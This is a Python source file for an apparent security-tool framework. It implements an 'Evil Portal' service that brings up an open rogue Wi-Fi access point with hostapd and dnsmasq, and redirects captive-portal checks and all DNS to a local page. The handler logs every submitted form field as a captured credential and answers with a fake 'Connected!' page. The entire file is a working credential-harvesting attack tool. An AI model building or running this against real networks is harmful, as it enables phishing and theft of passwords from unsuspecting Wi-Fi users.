"""Process-wide singleton for the Evil Portal background service."""
from __future__ import annotations

import http.server
import json
import threading
import time
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from flint.core.background_service import BackgroundServiceRuntime
from flint.core.service_registry import flint_background_service


_SUCCESS_PAGE = (
    "<!DOCTYPE html><html><head><meta charset='UTF-8'><title>Connected</title>"
    "<style>body{font-family:sans-serif;background:#fff;display:flex;"
    "justify-content:center;align-items:center;height:100vh;margin:0;text-align:center}"
    "</style></head><body><div>"
    "<h2 style='color:#1a73e8'>&#10003; Connected!</h2>"
    "<p>You are now connected to the internet.</p>"
    "</div></body></html>"
)


class _PortalHTTPHandler(http.server.BaseHTTPRequestHandler):
    portal_html: str = ""
    capture_cb: Any = None

    def log_message(self, fmt: str, *args: object) -> None:
        pass

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        captive_paths = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt", "/redirect",
            "/success.txt", "/canonical.html", "/fwlink",
        }
        if self.path in captive_paths or self.path.startswith("/generate_204"):
            self.send_response(302)
            self.send_header("Location", "http://192.168.4.1/")
            self.end_headers()
            return
        self._send_html(self.__class__.portal_html)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(self.client_address[0], fields)
        self._send_html(_SUCCESS_PAGE)


@flint_background_service
class EvilPortalRuntime(BackgroundServiceRuntime):
    _ICON = chr(0xF1EB)  # fa-wifi

    def __init__(self) -> None:
        super().__init__()
        self._running = False
        self._ssid = ""
        self._iface = ""
        self._template_key = ""
        self._template_html = ""
        self._allow_internet = False
        self._credentials: list[dict] = []
        self._error: str | None = None
        self._http_server: http.server.HTTPServer | None = None
        self._lock = threading.Lock()

    @property
    def running(self) -> bool:
        return self._running

    @property
    def ssid(self) -> str:
        return self._ssid

    @property
    def iface(self) -> str:
        return self._iface

    @property
    def template(self) -> str:
        return self._template_key

    @property
    def allow_internet(self) -> bool:
        return self._allow_internet

    @property
    def error(self) -> str | None:
        return self._error

    @property
    def credentials(self) -> list[dict]:
        with self._lock:
            return list(self._credentials)

    def add_credential(self, ip: str, fields: dict, ctx: Any) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
            key = f"cred_{len(self._credentials)}"
        if ctx is not None:
            ctx.hal.storage_set(ctx, "evil_portal", key, json.dumps(entry))

    def stop(self, ctx: Any) -> None:
        self._running = False
        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None
        if ctx is None:
            self._remove_icon()
            return
        self._teardown_network(ctx)
        self._remove_icon()

    def _teardown_network(self, ctx: Any) -> None:
        """Kill hostapd/dnsmasq, release the AP interface, and hand the
        network stack back to NetworkManager. Used both by stop() and by
        _start_portal()'s failure path — a partial setup failure (e.g.
        hostapd succeeds but dnsmasq fails) must not leave hostapd running
        and NetworkManager stopped with no cleanup, which otherwise leaves
        the device with no working WiFi until manually recovered."""
        hal = ctx.hal
        self._kill_by_pidfile("/tmp/flint_portal/hostapd.pid", ctx)
        self._kill_by_pidfile("/tmp/flint_portal/dnsmasq.pid", ctx)
        hal.wifi_nat_down()
        hal.wifi_ap_down(self._iface)
        for service in ("NetworkManager", "networking", "dhcpcd"):
            code, _ = hal.sys_exec(["sudo", "systemctl", "restart", service])
            if code == 0:
                break

    def _kill_by_pidfile(self, pidfile: str, ctx: Any) -> None:
        try:
            pid = Path(pidfile).read_text().strip()
            if pid.isdigit():
                ctx.hal.sys_exec(["kill", pid])
                # Wait for the process to actually release its sockets
                # before returning — sending SIGTERM doesn't mean it has
                # exited yet. A quick stop+restart (e.g. pressing OK to
                # retry right after a failure) otherwise races the old
                # dnsmasq/hostapd's shutdown and hits "Address already in
                # use" — confirmed on hardware.
                for _ in range(20):  # up to ~2s
                    code, _ = ctx.hal.sys_exec(["kill", "-0", pid])
                    if code != 0:
                        break
                    time.sleep(0.1)
                else:
                    ctx.hal.sys_exec(["kill", "-9", pid])
            Path(pidfile).unlink(missing_ok=True)
        except (FileNotFoundError, OSError):
            pass

    def start(
        self,
        ssid: str,
        iface: str,
        template_key: str,
        template_html: str,
        allow_internet: bool,
        ctx: Any,
    ) -> None:
        if self._running:
            return
        self._ssid = ssid
        self._iface = iface
        self._template_key = template_key
        self._template_html = template_html
        self._allow_internet = allow_internet
        self._error = None
        self._credentials = []
        self._running = True
        self._add_icon()
        threading.Thread(target=self._start_portal, args=(ctx,), daemon=True).start()

    def _start_portal(self, ctx: Any) -> None:
        try:
            self._setup_network(ctx)
            self._run_http_server(ctx)
        except Exception as exc:
            self._error = str(exc)
            if ctx is not None:
                self._teardown_network(ctx)
        finally:
            self._running = False
            self._remove_icon()

    def _checked_exec(self, argv: list[str], ctx: Any) -> str:
        code, out = ctx.hal.sys_exec(argv)
        if code != 0:
            raise RuntimeError(f"{argv[0]} failed (exit {code}): {out[:80]}")
        return out

    def _setup_network(self, ctx: Any) -> None:
        hal = ctx.hal
        hostapd_conf = (
            f"interface={self._iface}\n"
            "driver=nl80211\n"
            f"ssid={self._ssid}\n"
            "hw_mode=g\nchannel=6\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n"
        )
        hal.sys_exec(["mkdir", "-p", "/tmp/flint_portal"])
        self._write_config("/tmp/flint_portal/hostapd.conf", hostapd_conf)

        dnsmasq_conf = (
            f"interface={self._iface}\n"
            "bind-interfaces\n"
            "dhcp-range=192.168.4.2,192.168.4.20,255.255.255.0,24h\n"
            "dhcp-option=3,192.168.4.1\ndhcp-option=6,192.168.4.1\n"
            "address=/#/192.168.4.1\n"
            "no-resolv\nno-poll\n"
            # Default lease file (/var/lib/misc/dnsmasq.leases) lives in a
            # root-owned directory the unprivileged flint user can't write
            # to — confirmed on hardware: "cannot open ... dnsmasq.leases".
            # Use the portal's own writable tmp dir instead.
            "dhcp-leasefile=/tmp/flint_portal/dnsmasq.leases\n"
        )
        self._write_config("/tmp/flint_portal/dnsmasq.conf", dnsmasq_conf)

        # NetworkManager keeps managing the interface unless told to stop —
        # it races hostapd for control of the nl80211 socket, which makes
        # hostapd intermittently fail with "nl80211: deinit ifname=<iface>"
        # depending on timing. stop() already restarts these services on
        # teardown; mirror that here before claiming the interface.
        # `sudo` here is authorized by the flint-network sudoers entry
        # (postinst) for these exact systemctl invocations — plain
        # unprivileged systemctl requires interactive polkit auth and
        # silently fails (nonzero exit) without it.
        for service in ("NetworkManager", "networking", "dhcpcd"):
            code, _ = hal.sys_exec(["sudo", "systemctl", "stop", service])
            if code == 0:
                break

        ctx.hal.wifi_ap_up(self._iface, "192.168.4.1/24")

        code, out = hal.sys_exec([
            "hostapd", "-B", "-P", "/tmp/flint_portal/hostapd.pid",
            "/tmp/flint_portal/hostapd.conf",
        ])
        if code != 0:
            raise RuntimeError(f"hostapd failed: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq", "--conf-file=/tmp/flint_portal/dnsmasq.conf",
            "--pid-file=/tmp/flint_portal/dnsmasq.pid",
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq failed: {out[:80]}")

        ctx.hal.wifi_nat_up(self._iface)

    def _write_config(self, path: str, content: str) -> None:
        with open(path, "w") as fh:
            fh.write(content)

    def _run_http_server(self, ctx: Any) -> None:
        capture_cb = lambda ip, fields: self.add_credential(ip, fields, ctx)  # noqa: E731
        portal_html = self._template_html

        class _Handler(_PortalHTTPHandler):
            pass

        _Handler.portal_html = portal_html
        _Handler.capture_cb = capture_cb

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except (PermissionError, OSError) as exc:
            raise RuntimeError(f"Cannot bind port 80: {exc}. Run flint as root.") from exc

        self._http_server.timeout = 0.5
        while self._running:
            self._http_server.handle_request()

    def should_autostart(self, ctx: Any) -> bool:
        return False

    def autostart(self, ctx: Any) -> None:
        pass


EVIL_PORTAL_RUNTIME = EvilPortalRuntime()
